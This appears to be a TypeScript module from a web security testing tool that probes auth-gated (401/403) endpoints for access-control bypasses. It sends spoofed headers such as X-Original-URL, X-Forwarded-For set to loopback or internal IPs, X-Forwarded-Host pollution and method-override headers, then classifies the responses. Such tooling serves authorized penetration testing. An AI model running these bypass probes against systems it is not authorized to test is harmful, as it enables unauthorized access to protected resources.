import { writeJson } from "../core/artifacts.js";
import { softBaseline } from "../core/baseline.js";
import { request } from "../core/http.js";
import { judge } from "../core/verdict.js";

/** Auth-header bypass family: route-override headers (X-Original-URL /
 *  X-Rewrite-URL — classic ASP.NET frontend-router bypass), internal-IP
 *  spoofing (X-Custom-IP-Authorization, X-Forwarded-For loopback),
 *  X-Forwarded-Host pollution, and method-tunneling overrides
 *  (X-HTTP-Method-Override etc.) on endpoints the recon already found
 *  to be auth-gated (401/403). Deterministic differential verdicts. */

export interface HeaderBypassInput {
  /** URLs that returned 401/403 anonymously (auth_probe output or manual). */
  readonly urls: string[];
  readonly outputRoot: string;
  readonly cookie?: string;
  readonly headers?: Record<string, string>;
  readonly proxy?: string;
  readonly timeoutMs?: number;
  readonly maxUrls?: number;
}

export interface HeaderBypassResult {
  readonly probed: number;
  readonly attempts: {
    url: string;
    technique: string;
    headerName: string;
    baseline: number;
    tampered: number;
    verdict: "bypassed" | "no-change" | "softer-error" | "shell-suspect";
    note?: string;
  }[];
  readonly bypasses: { url: string; technique: string; headerName: string; baseline: number; tampered: number; note?: string }[];
  readonly artifacts: { path: string; bytes: number }[];
}

/** Each technique: one header set. Verdict rules fixed:
 *  - bypassed: baseline 401/403 -> 2xx whose CONTENT is real (core/verdict hit:
 *    not a login page, soft-404 fallback, denied-ish 200, WAF page or SPA shell)
 *  - softer-error: 401/403 -> 4xx/5xx other than 401/403 (server behaves differently — worth eyes)
 *  - shell-suspect: 2xx SPA index / skeleton (core/verdict shell-page)
 *  - no-change otherwise (same wall, login redirect, soft-404, denied-ish 200, WAF, transport error) */
const TECHNIQUES: { name: string; headers: Record<string, string> }[] = [
  { name: "aspnet-original-url", headers: { "x-original-url": "/" } },
  { name: "aspnet-rewrite-url", headers: { "x-rewrite-url": "/" } },
  { name: "aspnet-original-url-self", headers: { "x-original-url": "" } },
  { name: "custom-ip-authz-localhost", headers: { "x-custom-ip-authorization": "127.0.0.1" } },
  { name: "custom-ip-authz-internal", headers: { "x-custom-ip-authorization": "10.0.0.1" } },
  { name: "xff-localhost", headers: { "x-forwarded-for": "127.0.0.1" } },
  { name: "xff-internal", headers: { "x-forwarded-for": "10.0.0.1" } },
  { name: "xff-xorigin-internal", headers: { "x-forwarded-for": "10.0.0.1", "x-originating-ip": "10.0.0.1", "x-remote-ip": "10.0.0.1", "x-remote-addr": "10.0.0.1", "x-client-ip": "10.0.0.1" } },
  { name: "xfh-pollution", headers: { "x-forwarded-host": "localhost" } },
  { name: "xfh-internal", headers: { "x-forwarded-host": "127.0.0.1" } },
  { name: "method-override-put", headers: { "x-http-method-override": "PUT" } },
  { name: "method-override-delete", headers: { "x-http-method-override": "DELETE" } },
  { name: "method-override-post", headers: { "x-method-override": "POST" } },
  { name: "method-override-query", headers: {} }, // handled via ?_method= below
];

const GATED = new Set([401, 403]);

export const probeHeaderBypass = async (input: HeaderBypassInput): Promise<HeaderBypassResult> => {
  const opts = { proxy: input.proxy, timeoutMs: input.timeoutMs ?? 8000, identity: { kind: "cookie", value: input.cookie } as const };

  const urls = input.urls.slice(0, input.maxUrls ?? 20);
  const attempts: HeaderBypassResult["attempts"] = [];
  const bypasses: HeaderBypassResult["bypasses"] = [];

  for (const url of urls) {
    const baseline = await request(url, { ...opts, method: "GET", headers: input.headers });
    if (!GATED.has(baseline.status)) continue; // only probe gated endpoints
    // Soft-404 shape of this origin: a 2xx that is really the router's "not found" page is not a bypass.
    const soft = await softBaseline(url, { proxy: input.proxy, timeoutMs: input.timeoutMs ?? 8000, headers: input.headers, identity: opts.identity });
    let origin: string; try { origin = new URL(url).origin; } catch { continue; }
    const requestedPath = new URL(url).pathname;

    for (const t of TECHNIQUES) {
      let target = url;
      let headers: Record<string, string> = { ...input.headers, ...t.headers };
      if (t.name === "method-override-query") {
        const u = new URL(url);
        u.searchParams.set("_method", "PUT");
        target = u.toString();
        headers = { ...input.headers };
      }
      const r = await request(target, { ...opts, method: "GET", headers });
      if (r.status === 0) continue;
      const headerName = Object.keys(t.headers)[0] ?? "?_method=";
      // One judgment: login redirects/pages, soft-404 fallbacks, denied-ish 200s, WAF
      // pages, SPA shells and transport errors are decided in core/verdict.
      const j = judge({ denied: baseline, soft, unchanged: baseline }, { ...r, url: target }, { requestedPath });
      let verdict: HeaderBypassResult["attempts"][number]["verdict"];
      let note: string | undefined;
      if (j.kind === "hit") {
        verdict = "bypassed";
        note = j.confidence === "confirmed" ? undefined : `probable: ${j.evidence}`;
      } else if (j.reason === "shell-page") { verdict = "shell-suspect"; note = j.evidence; }
      // Module-specific: a DIFFERENT error status means the header reached a code path the plain request never did.
      else if ((j.reason === "error" || j.reason === "denied") && r.status !== baseline.status && !GATED.has(r.status)) { verdict = "softer-error"; note = j.reason; }
      else { verdict = "no-change"; note = j.reason; }
      attempts.push({ url, technique: t.name, headerName, baseline: baseline.status, tampered: r.status, verdict, note });
      if (verdict === "bypassed") bypasses.push({ url, technique: t.name, headerName, baseline: baseline.status, tampered: r.status, note });
    }
  }

  const artifact = await writeJson(input.outputRoot, "header_bypass.json", { probed: urls.length, attempts, bypasses });
  return { probed: urls.length, attempts, bypasses, artifacts: [artifact] };
};
